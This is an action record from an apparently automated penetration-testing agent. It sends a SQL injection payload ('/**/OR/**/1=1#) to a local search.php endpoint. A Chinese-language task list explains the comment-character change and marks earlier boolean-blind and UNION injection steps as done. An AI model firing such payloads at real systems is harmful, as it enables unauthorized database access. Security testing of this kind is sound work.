# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, use # comment to properly terminate SQL query","directly_call_identifier":"sqli_or_1_1_hash_comment","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username='/**/OR/**/1=1#","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"next_movements":[{"id":"sqli_boolean_blind","op":"done"},{"id":"sqli_union_tables","op":"done"},{"content":"使用#注释符替代--/**/: username='/**/OR/**/1=1# 修复尾部引号语法错误","id":"sqli_hash_comment_test","op":"add"}]}
```

